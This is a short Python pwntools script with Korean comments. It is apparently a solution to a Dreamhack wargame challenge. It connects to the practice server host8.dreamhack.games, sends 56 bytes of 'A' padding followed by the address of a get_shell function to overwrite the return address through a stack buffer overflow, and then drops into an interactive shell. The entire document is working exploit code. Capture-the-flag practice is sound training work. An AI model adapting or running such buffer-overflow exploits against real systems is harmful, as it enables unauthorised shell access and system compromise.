from pwn import *

# 드림핵 서버 접속
host = "host8.dreamhack.games"
port = 14871

p = remote(host, port)

# 타겟 함수(get_shell)의 주소
get_shell = 0x4006aa


# 페이로드 구성
# buf(40) + dummy(8) + SFP(8) 
payload = b"A" * 56
payload += p64(get_shell)

# 공격 전송
p.sendlineafter(b"Input: ", payload)

# 쉘 획득
p.interactive()                                        
